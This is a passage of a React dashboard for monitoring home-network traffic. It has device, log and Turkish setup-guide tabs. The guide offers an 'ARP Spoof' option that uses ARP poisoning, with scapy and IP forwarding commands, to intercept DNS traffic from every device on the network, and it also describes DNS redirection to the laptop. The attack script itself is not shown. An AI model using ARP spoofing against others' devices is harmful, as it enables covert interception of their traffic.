                    {connections.length === 0 && (
                      <div className="h-44 flex flex-col items-center justify-center text-slate-400 gap-2">
                        <Clock className="w-8 h-8 text-slate-300 animate-pulse" />
                        <p className="text-xs">Waiting for router connection packets...</p>
                      </div>
                    )}
                  </div>
                </div>

              </div>
            </motion.div>
          )}

          {/* TAB 2: DEVICES */}
          {activeTab === "devices" && (
            <motion.div
              initial={{ opacity: 0, y: 15 }}
              animate={{ opacity: 1, y: 0 }}
              exit={{ opacity: 0, y: -15 }}
              transition={{ duration: 0.25 }}
              className="space-y-6"
            >
              <div className="bg-white rounded-2xl border border-slate-200/60 p-6 shadow-sm">
                <div className="flex flex-col sm:flex-row justify-between items-start sm:items-center gap-4 border-b border-slate-100 pb-5 mb-5">
                  <div>
                    <h2 className="text-lg font-bold text-slate-950">Device Administration</h2>
                    <p className="text-xs text-slate-500 mt-0.5">Edit device nicknames, assign device category icons, or block/allow access.</p>
                  </div>
                  <div className="flex items-center gap-2">
                    <button 
                      onClick={handleClearAllDevices}
                      className="px-3.5 py-1.8 bg-rose-50 hover:bg-rose-100 text-rose-700 border border-rose-200 rounded-xl text-xs font-semibold flex items-center gap-1.5 transition-all"
                    >
                      <Trash2 className="w-4 h-4" /> Hepsini Temizle
                    </button>
                    <button 
                      onClick={() => {
                        setEditingDevice({ id: `MOCK:${Math.random().toString(36).substring(2, 6).toUpperCase()}`, name: "New Laptop", type: "laptop", ip: "192.168.1.50" });
                        setEditName("Custom Dev Machine");
                        setEditType("laptop");
                        setEditIp("192.168.1.88");
                      }}
                      className="px-3.5 py-1.8 bg-indigo-600 hover:bg-indigo-700 text-white rounded-xl text-xs font-semibold shadow-sm flex items-center gap-1.5 transition-all"
                    >
                      <Plus className="w-4 h-4" /> Add Mock Device
                    </button>
                  </div>
                </div>

                <div className="overflow-x-auto">
                  <table className="w-full text-left border-collapse">
                    <thead>
                      <tr className="border-b border-slate-100 text-slate-400 text-xs font-bold tracking-wider">
                        <th className="py-3 px-4">DEVICE</th>
                        <th className="py-3 px-4">IP & MAC</th>
                        <th className="py-3 px-4">TOTAL TRAFFIC</th>
                        <th className="py-3 px-4">LAST VISITED WEBSITE</th>
                        <th className="py-3 px-4">GATEWAY RULE</th>
                        <th className="py-3 px-4 text-right">ACTION</th>
                      </tr>
                    </thead>
                    <tbody className="divide-y divide-slate-50 text-xs">
                      {devicesList.map((dev) => {
                        // Find last active domain for this device
                        const lastConn = connections.find((c) => c.deviceId === dev.id);
                        return (
                          <tr key={dev.id} className="hover:bg-slate-50/60 transition-colors">
                            <td className="py-4 px-4 flex items-center gap-3">
                              <div className="w-10 h-10 rounded-xl bg-slate-50 border border-slate-100 flex items-center justify-center">
                                <DeviceIcon type={dev.type} />
                              </div>
                              <div>
                                <p className="font-bold text-slate-950 text-sm">{dev.name}</p>
                                <span className="inline-flex items-center px-1.5 py-0.2 rounded text-[9px] font-bold uppercase mt-1 bg-slate-100 text-slate-600">
                                  {dev.type}
                                </span>
                              </div>
                            </td>
                            <td className="py-4 px-4 font-mono">
                              <div className="text-slate-800 font-semibold">{dev.ip}</div>
                              <div className="text-[10px] text-slate-400 mt-0.5">{dev.id}</div>
                            </td>
                            <td className="py-4 px-4 font-bold text-slate-900">
                              {formatBytes(dev.totalBandwidth)}
                            </td>
                            <td className="py-4 px-4">
                              {lastConn ? (
                                <div className="max-w-[150px] truncate">
                                  <span className="font-semibold text-slate-800">{lastConn.domain}</span>
                                  <p className="text-[10px] text-slate-400 font-mono mt-0.5">{lastConn.protocol}</p>
                                </div>
                              ) : (
                                <span className="text-slate-400">No recent traffic</span>
                              )}
                            </td>
                            <td className="py-4 px-4">
                              <span className={cn("inline-flex items-center gap-1 px-2.5 py-1 rounded-full text-[10px] font-semibold uppercase",
                                dev.isOnline ? "bg-emerald-50 text-emerald-700 border border-emerald-100" : "bg-rose-50 text-rose-700 border border-rose-100"
                              )}>
                                {dev.isOnline ? <Unlock className="w-3 h-3" /> : <Lock className="w-3 h-3" />}
                                {dev.isOnline ? "Allowed" : "Blocked"}
                              </span>
                            </td>
                            <td className="py-4 px-4 text-right">
                              <div className="flex justify-end gap-2">
                                <button 
                                  onClick={() => handleToggleBlock(dev)}
                                  className={cn("p-1.5 rounded-lg border text-[10px] font-semibold transition-all uppercase", 
                                    dev.isOnline ? "border-rose-200 text-rose-600 hover:bg-rose-50" : "border-emerald-200 text-emerald-600 hover:bg-emerald-50"
                                  )}
                                >
                                  {dev.isOnline ? "Block" : "Allow"}
                                </button>
                                <button 
                                  onClick={() => {
                                    setEditingDevice(dev);
                                    setEditName(dev.name);
                                    setEditType(dev.type);
                                    setEditIp(dev.ip);
                                  }}
                                  className="p-1.5 border border-slate-200 text-slate-600 hover:text-slate-900 rounded-lg hover:bg-slate-50"
                                  title="Düzenle"
                                >
                                  <Edit2 className="w-3.5 h-3.5" />
                                </button>
                                <button 
                                  onClick={() => handleDeleteDevice(dev.id)}
                                  className="p-1.5 border border-rose-200 text-rose-600 hover:bg-rose-50 rounded-lg"
                                  title="Sil"
                                >
                                  <Trash2 className="w-3.5 h-3.5" />
                                </button>
                              </div>
                            </td>
                          </tr>
                        );
                      })}
                    </tbody>
                  </table>
                </div>
              </div>
            </motion.div>
          )}

          {/* TAB 3: LOGS */}
          {activeTab === "logs" && (
            <motion.div
              initial={{ opacity: 0, y: 15 }}
              animate={{ opacity: 1, y: 0 }}
              exit={{ opacity: 0, y: -15 }}
              transition={{ duration: 0.25 }}
              className="space-y-6"
            >
              <div className="bg-white rounded-2xl border border-slate-200/60 p-6 shadow-sm space-y-5">
                <div className="flex flex-col md:flex-row justify-between items-start md:items-center gap-4">
                  <div>
                    <h2 className="text-lg font-bold text-slate-950">Gateway Connection Logs</h2>
                    <p className="text-xs text-slate-500 mt-0.5">Analyze and filter all network packets captured by NexusOS.</p>
                  </div>
                  <div className="flex items-center gap-2 text-xs font-bold text-slate-400">
                    <RefreshCw className="w-3.5 h-3.5 animate-spin text-indigo-500" /> Real-Time Sync Active
                  </div>
                </div>

                {/* Filter Controls Row */}
                <div className="grid grid-cols-1 md:grid-cols-4 gap-4 bg-slate-50 p-4 rounded-xl border border-slate-100">
                  <div className="relative">
                    <Search className="absolute left-3 top-1/2 -translate-y-1/2 w-4 h-4 text-slate-400" />
                    <input 
                      type="text" 
                      placeholder="Search website, IP or device..."
                      value={logSearch}
                      onChange={(e) => setLogSearch(e.target.value)}
                      className="w-full pl-9 pr-3 py-2 bg-white border border-slate-200 rounded-lg text-xs focus:outline-none focus:ring-1 focus:ring-indigo-500"
                    />
                  </div>

                  <div>
                    <select 
                      value={logProtoFilter} 
                      onChange={(e) => setLogProtoFilter(e.target.value)}
                      className="w-full px-3 py-2 bg-white border border-slate-200 rounded-lg text-xs focus:outline-none"
                    >
                      <option value="ALL">All Protocols</option>
                      <option value="HTTPS">HTTPS</option>
                      <option value="HTTP">HTTP</option>
                      <option value="DNS">DNS</option>
                      <option value="TCP">TCP</option>
                      <option value="UDP">UDP</option>
                    </select>
                  </div>

                  <div>
                    <select 
                      value={logDeviceFilter} 
                      onChange={(e) => setLogDeviceFilter(e.target.value)}
                      className="w-full px-3 py-2 bg-white border border-slate-200 rounded-lg text-xs focus:outline-none"
                    >
                      <option value="ALL">All Devices</option>
                      {devicesList.map((d) => (
                        <option key={d.id} value={d.id}>{d.name}</option>
                      ))}
                    </select>
                  </div>

                  <div className="flex justify-end items-center gap-2">
                    <span className="text-xs text-slate-500 font-semibold">{filteredConnections.length} logs found</span>
                    <button 
                      onClick={() => {
                        setLogSearch("");
                        setLogProtoFilter("ALL");
                        setLogDeviceFilter("ALL");
                      }}
                      className="p-1 px-2 border border-slate-200 bg-white hover:bg-slate-100 rounded text-[10px] font-bold text-slate-600 transition-all"
                    >
                      Reset
                    </button>
                  </div>
                </div>

                {/* Table Feed */}
                <div className="overflow-x-auto">
                  <table className="w-full text-left border-collapse">
                    <thead>
                      <tr className="border-b border-slate-100 text-slate-400 text-xs font-bold uppercase tracking-wider">
                        <th className="py-2.5 px-3">TIMESTAMP</th>
                        <th className="py-2.5 px-3">PROTOCOL</th>
                        <th className="py-2.5 px-3">DESTINATION HOST</th>
                        <th className="py-2.5 px-3">CLIENT DEVICE</th>
                        <th className="py-2.5 px-3">DEVICE IP</th>
                        <th className="py-2.5 px-3 text-right">BYTES RECEIVED</th>
                      </tr>
                    </thead>
                    <tbody className="divide-y divide-slate-50 text-xs font-mono">
                      {filteredConnections.map((conn) => {
                        const dev = devices[conn.deviceId];
                        return (
                          <tr key={conn.id} className="hover:bg-slate-50/50 transition-colors">
                            <td className="py-3 px-3 text-slate-400">
                              {new Date(conn.timestamp).toLocaleTimeString()}
                            </td>
                            <td className="py-3 px-3">
                              <span className={cn("px-1.5 py-0.5 rounded text-[10px] font-bold font-mono",
                                conn.protocol === "HTTPS" && "bg-blue-50 text-blue-700 border border-blue-100",
                                conn.protocol === "HTTP" && "bg-orange-50 text-orange-700 border border-orange-100",
                                conn.protocol === "DNS" && "bg-emerald-50 text-emerald-700 border border-emerald-100",
                                conn.protocol === "TCP" && "bg-slate-100 text-slate-700",
                                conn.protocol === "UDP" && "bg-amber-50 text-amber-700"
                              )}>
                                {conn.protocol}
                              </span>
                            </td>
                            <td className="py-3 px-3 text-slate-800 font-semibold font-sans">
                              {conn.domain}
                            </td>
                            <td className="py-3 px-3 text-slate-700 font-sans font-bold">
                              {dev ? dev.name : "Discovered Device"}
                            </td>
                            <td className="py-3 px-3 text-slate-500">
                              {conn.ip}
                            </td>
                            <td className="py-3 px-3 text-right font-bold text-slate-900">
                              {formatBytes(conn.bytes)}
                            </td>
                          </tr>
                        );
                      })}
                      {filteredConnections.length === 0 && (
                        <tr>
                          <td colSpan={6} className="py-12 text-center text-slate-400">
                            No packet entries matched the selected filters.
                          </td>
                        </tr>
                      )}
                    </tbody>
                  </table>
                </div>
              </div>
            </motion.div>
          )}

          {/* TAB 4: SETUP GUIDE */}
          {activeTab === "setup" && (
            <motion.div
              initial={{ opacity: 0, y: 15 }}
              animate={{ opacity: 1, y: 0 }}
              exit={{ opacity: 0, y: -15 }}
              transition={{ duration: 0.25 }}
              className="space-y-6"
            >
              <div className="bg-white rounded-2xl border border-slate-200/60 p-6 shadow-sm space-y-6">
                <div className="flex flex-col sm:flex-row justify-between items-start sm:items-center gap-4 border-b border-slate-100 pb-5">
                  <div>
                    <h2 className="text-lg font-bold text-slate-950 flex items-center gap-2">
                      <Monitor className="w-5 h-5 text-indigo-600" /> Ağınızdaki Tüm Cihazları Panele Bağlama Rehberi
                    </h2>
                    <p className="text-xs text-slate-500 mt-1">
                      ZTE H3600P v9 modeminize bağlı telefon, TV, tablet ve bilgisayarların anlık internet trafiklerini bu panele akıtmak için aşağıdaki gelişmiş yöntemlerden birini seçebilirsiniz.
                    </p>
                  </div>
                  
                  {/* Method Selectors */}
                  <div className="flex gap-1.5 p-1 bg-slate-100 rounded-xl border border-slate-200/40">
                    <button
                      onClick={() => setSetupMethod("dns")}
                      className={cn("px-3 py-1.5 rounded-lg text-xs font-bold transition-all",
                        setupMethod === "dns" ? "bg-white text-indigo-600 shadow-sm" : "text-slate-600 hover:text-slate-900"
                      )}
                    >
                      🛡️ DNS Proxy (Önerilen)
                    </button>
                    <button
                      onClick={() => setSetupMethod("arp")}
                      className={cn("px-3 py-1.5 rounded-lg text-xs font-bold transition-all",
                        setupMethod === "arp" ? "bg-white text-indigo-600 shadow-sm" : "text-slate-600 hover:text-slate-900"
                      )}
                    >
                      ⚔️ ARP Spoof (Aktif)
                    </button>
                    <button
                      onClick={() => setSetupMethod("simulator")}
                      className={cn("px-3 py-1.5 rounded-lg text-xs font-bold transition-all",
                        setupMethod === "simulator" ? "bg-white text-indigo-600 shadow-sm" : "text-slate-600 hover:text-slate-900"
                      )}
                    >
                      💻 Tek Cihaz / Simülatör
                    </button>
                  </div>
                </div>

                <div className="grid grid-cols-1 md:grid-cols-3 gap-6">
                  
                  {/* Step list depending on method */}
                  <div className="space-y-4 md:col-span-1">
                    {setupMethod === "dns" && (
                      <>
                        <div className="p-4 rounded-xl bg-indigo-50/50 border border-indigo-100/40 space-y-2">
                          <h4 className="text-xs font-bold text-indigo-950 uppercase tracking-wider">NEDEN BU YÖNTEM?</h4>
                          <p className="text-[11px] text-indigo-900 leading-relaxed">
                            En kararlı, güvenli ve profesyonel yöntemdir. Laptop'unuzu ağ için geçici bir DNS sunucusu yapar. Cihazların internet hızı hiç yavaşlamaz.
                          </p>
                        </div>

                        <div className="p-4 rounded-xl bg-slate-50 border border-slate-100 space-y-3">
                          <h3 className="text-xs font-bold text-slate-900 uppercase tracking-wider flex items-center gap-1.5 text-indigo-700">
                            <span className="w-5 h-5 rounded-full bg-indigo-600 text-white flex items-center justify-center text-[10px]">1</span>
                            Ajanı Yönetici Olarak Çalıştırın
                          </h3>
                          <p className="text-[11px] text-slate-600 leading-relaxed">
                            Yandaki kodu kopyalayıp bilgisayarınızda <code className="font-mono text-xs bg-slate-200 px-1 py-0.5 rounded">dns_monitor.py</code> olarak kaydedin. Port 53'ü dinlemek için terminali <strong>Yönetici (Sudo)</strong> olarak açıp çalıştırın:
                          </p>
                          <pre className="bg-slate-900 text-emerald-400 text-[10px] p-2.5 rounded-lg font-mono">sudo python dns_monitor.py</pre>
                        </div>

                        <div className="p-4 rounded-xl bg-slate-50 border border-slate-100 space-y-3">
                          <h3 className="text-xs font-bold text-slate-900 uppercase tracking-wider flex items-center gap-1.5 text-indigo-700">
                            <span className="w-5 h-5 rounded-full bg-indigo-600 text-white flex items-center justify-center text-[10px]">2</span>
                            ZTE Modem Ayarını Yapın
                          </h3>
                          <p className="text-[11px] text-slate-600 leading-relaxed">
                            Tarayıcınızdan modem arayüzünüze girin (genelde <code className="font-mono">192.168.1.1</code>). <strong className="text-slate-900">Yerel Ağ (Local Network) &gt; LAN &gt; DHCP Server</strong> sekmesine gidin.
                          </p>
                          <p className="text-[11px] text-slate-600 leading-relaxed">
                            <strong className="text-slate-900">Primary DNS (Birincil DNS)</strong> ayarını bu Laptop'un yerel IP adresiyle değiştirip kaydedin.
                          </p>
                        </div>

                        <div className="p-4 rounded-xl bg-slate-50 border border-slate-100 space-y-3">
                          <h3 className="text-xs font-bold text-slate-900 uppercase tracking-wider flex items-center gap-1.5 text-indigo-700">
                            <span className="w-5 h-5 rounded-full bg-indigo-600 text-white flex items-center justify-center text-[10px]">3</span>
                            Akışı İzleyin
                          </h3>
                          <p className="text-[11px] text-slate-600 leading-relaxed">
                            Modeme bağlı tüm cihazların (telefonlar, akıllı TV'ler) girdiği web sitelerinin domain isimleri anında sol taraftaki listeye ve grafiklere dökülmeye başlayacaktır!
                          </p>
                        </div>
                      </>
                    )}

                    {setupMethod === "arp" && (
                      <>
                        <div className="p-4 rounded-xl bg-rose-50/50 border border-rose-100/40 space-y-2">
                          <h4 className="text-xs font-bold text-rose-950 uppercase tracking-wider">NEDEN BU YÖNTEM?</h4>
                          <p className="text-[11px] text-rose-900 leading-relaxed">
                            Modem ayarlarına hiç dokunmadan, ağdaki tüm cihazların trafiğini laptop üzerinden geçirerek (ARP Poisoning yöntemiyle) DNS isteklerini havadan koklar.
                          </p>
                        </div>

                        <div className="p-4 rounded-xl bg-slate-50 border border-slate-100 space-y-3">
                          <h3 className="text-xs font-bold text-slate-900 uppercase tracking-wider flex items-center gap-1.5 text-indigo-700">
                            <span className="w-5 h-5 rounded-full bg-indigo-600 text-white flex items-center justify-center text-[10px]">1</span>
                            Scapy Kütüphanesini Kurun
                          </h3>
                          <p className="text-[11px] text-slate-600 leading-relaxed">
                            Bu yöntem gelişmiş paket analizi yaptığı için Python paket yöneticinizden scapy kütüphanesini kurmalısınız:
                          </p>
                          <pre className="bg-slate-900 text-emerald-400 text-[10px] p-2.5 rounded-lg font-mono">pip install scapy</pre>
                        </div>

                        <div className="p-4 rounded-xl bg-slate-50 border border-slate-100 space-y-3">
                          <h3 className="text-xs font-bold text-slate-900 uppercase tracking-wider flex items-center gap-1.5 text-indigo-700">
                            <span className="w-5 h-5 rounded-full bg-indigo-600 text-white flex items-center justify-center text-[10px]">2</span>
                            Ajanı Çalıştırın
                          </h3>
                          <p className="text-[11px] text-slate-600 leading-relaxed">
                            Yandaki kodu kopyalayarak bilgisayarınızda <code className="font-mono text-xs bg-slate-200 px-1 py-0.5 rounded">arp_monitor.py</code> olarak kaydedin ve yönetici haklarıyla başlatın:
                          </p>
                          <pre className="bg-slate-900 text-emerald-400 text-[10px] p-2.5 rounded-lg font-mono">sudo python arp_monitor.py</pre>
                        </div>

                        <div className="p-4 rounded-xl bg-slate-50 border border-slate-100 space-y-3">
                          <h3 className="text-xs font-bold text-slate-900 uppercase tracking-wider flex items-center gap-1.5 text-indigo-700">
                            <span className="w-5 h-5 rounded-full bg-indigo-600 text-white flex items-center justify-center text-[10px]">3</span>
                            IP Yönlendirmeyi Açın
                          </h3>
                          <p className="text-[11px] text-slate-600 leading-relaxed">
                            Diğer cihazların internetinin kesilmemesi için laptop'unuzda IP yönlendiriciyi aktif etmeniz gerekebilir:
                          </p>
                          <pre className="bg-slate-900 text-emerald-400 text-[10px] p-2.5 rounded-lg font-mono">sudo sysctl -w net.ipv4.ip_forward=1</pre>
                        </div>
                      </>
                    )}

                    {setupMethod === "simulator" && (
                      <>
                        <div className="p-4 rounded-xl bg-indigo-50/50 border border-indigo-100/40 space-y-2">
                          <h4 className="text-xs font-bold text-indigo-950 uppercase tracking-wider">NEDEN BU YÖNTEM?</h4>
                          <p className="text-[11px] text-indigo-900 leading-relaxed">
                            En hızlı test yöntemidir. Sadece kendi laptop'unuzu tek bir cihaz olarak sisteme tanıtır ve simüle paketler göndererek dashboard'un çalıştığını doğrular.
                          </p>
                        </div>

                        <div className="p-4 rounded-xl bg-slate-50 border border-slate-100 space-y-3">
                          <h3 className="text-xs font-bold text-slate-900 uppercase tracking-wider flex items-center gap-1.5 text-indigo-700">
                            <span className="w-5 h-5 rounded-full bg-indigo-600 text-white flex items-center justify-center text-[10px]">1</span>
                            Python Kontrolü
                          </h3>
                          <p className="text-[11px] text-slate-600 leading-relaxed">
                            Bilgisayarınızda standart bir terminal açın ve python kurulu mu diye test edin:
                          </p>
                          <pre className="bg-slate-900 text-emerald-400 text-[10px] p-2.5 rounded-lg font-mono">python --version</pre>
                        </div>

                        <div className="p-4 rounded-xl bg-slate-50 border border-slate-100 space-y-3">
                          <h3 className="text-xs font-bold text-slate-900 uppercase tracking-wider flex items-center gap-1.5 text-indigo-700">
                            <span className="w-5 h-5 rounded-full bg-indigo-600 text-white flex items-center justify-center text-[10px]">2</span>
                            Çalıştırın
                          </h3>
                          <p className="text-[11px] text-slate-600 leading-relaxed">
                            Yandaki kodu kopyalayarak <code className="font-mono text-xs bg-slate-200 px-1 py-0.5 rounded">monitor.py</code> olarak kaydedin ve direkt çalıştırın:
                          </p>
                          <pre className="bg-slate-900 text-emerald-400 text-[10px] p-2.5 rounded-lg font-mono">python monitor.py</pre>
                        </div>
                      </>
                    )}
                  </div>

                  {/* Code Block Container */}
                  <div className="bg-slate-950 rounded-2xl border border-slate-900 p-6 md:col-span-2 relative text-slate-300">
                    <div className="flex justify-between items-center mb-4">
                      <div className="flex items-center gap-2">
                        <div className="w-3 h-3 rounded-full bg-rose-500" />
                        <div className="w-3 h-3 rounded-full bg-amber-500" />
                        <div className="w-3 h-3 rounded-full bg-emerald-500" />
                        <span className="text-[10px] font-mono text-slate-500 ml-2">
                          {setupMethod === "dns" ? "dns_monitor.py" : setupMethod === "arp" ? "arp_monitor.py" : "monitor.py"}
                        </span>
                      </div>
                      <button 
                        onClick={copyToClipboard}
                        className="px-3 py-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 text-slate-300 hover:text-white text-xs font-semibold flex items-center gap-1.5 transition-all shadow-sm"
                      >
                        {copied ? <Check className="w-3.5 h-3.5 text-emerald-400" /> : <Copy className="w-3.5 h-3.5" />}
                        {copied ? "Kopyalandı!" : "Kodu Kopyala"}
                      </button>
                    </div>

                    <div className="max-h-[420px] overflow-y-auto font-mono text-xs text-indigo-300 leading-relaxed pr-2">
                      <pre>
                        {setupMethod === "dns" ? dnsScript : setupMethod === "arp" ? arpScript : simulatorScript}
                      </pre>
                    </div>
                  </div>

                </div>
              </div>
            </motion.div>
          )}

        </AnimatePresence>
      </main>

      {/* Edit Modal Dialog */}
      {editingDevice && (
        <div className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-slate-950/40 backdrop-blur-sm animate-in fade-in duration-200">
          <div className="bg-white rounded-2xl border border-slate-200/80 shadow-2xl w-full max-w-md overflow-hidden animate-in zoom-in-95 duration-250">
            <div className="p-6">
              <div className="flex justify-between items-center mb-5">
                <h3 className="text-base font-bold text-slate-950">Update Network Device Specifications</h3>
                <span className="text-[10px] font-mono bg-slate-100 px-1.5 py-0.5 rounded text-slate-500">{editingDevice.id}</span>
              </div>
              
              <div className="space-y-4">
                <div>
                  <label className="block text-xs font-bold text-slate-500 uppercase tracking-wider mb-1.5">Custom Display Name</label>
                  <input
                    type="text"
                    value={editName}
                    onChange={(e) => setEditName(e.target.value)}
                    className="w-full px-3.5 py-2.5 bg-slate-50 hover:bg-slate-100 focus:bg-white border border-slate-200 focus:border-indigo-500 focus:ring-1 focus:ring-indigo-500 rounded-xl text-xs font-semibold focus:outline-none transition-all"
                    placeholder="e.g. Work PC"
                  />
                </div>
                
                <div>
                  <label className="block text-xs font-bold text-slate-500 uppercase tracking-wider mb-1.5">Device Type Category</label>
                  <select
                    value={editType}
                    onChange={(e) => setEditType(e.target.value)}
                    className="w-full px-3.5 py-2.5 bg-slate-50 hover:bg-slate-100 focus:bg-white border border-slate-200 focus:border-indigo-500 rounded-xl text-xs font-semibold focus:outline-none transition-all"
                  >
                    <option value="laptop">Laptop / PC</option>
                    <option value="mobile">Smartphone / Tablet</option>
                    <option value="iot">Smart TV / IoT Appliance</option>
                    <option value="gaming">Gaming Console</option>
                  </select>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-500 uppercase tracking-wider mb-1.5">Assigned IP Address</label>
                  <input
                    type="text"
                    value={editIp}
                    onChange={(e) => setEditIp(e.target.value)}
                    className="w-full px-3.5 py-2.5 bg-slate-50 hover:bg-slate-100 focus:bg-white border border-slate-200 focus:border-indigo-500 focus:ring-1 focus:ring-indigo-500 rounded-xl text-xs font-mono focus:outline-none transition-all"
                  />
                </div>
                
                <div className="pt-4 flex gap-3">
                  <button
                    onClick={() => setEditingDevice(null)}
                    className="flex-1 px-4 py-2.5 text-xs font-semibold text-slate-700 bg-white border border-slate-200 hover:bg-slate-50 rounded-xl focus:outline-none transition-all"
                  >
                    Cancel
                  </button>
                  <button
                    onClick={handleSaveDevice}
                    className="flex-1 px-4 py-2.5 text-xs font-semibold text-white bg-indigo-600 hover:bg-indigo-700 rounded-xl focus:outline-none shadow-md shadow-indigo-600/10 transition-all"
                  >
                    Save Changes
                  </button>
                </div>
              </div>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
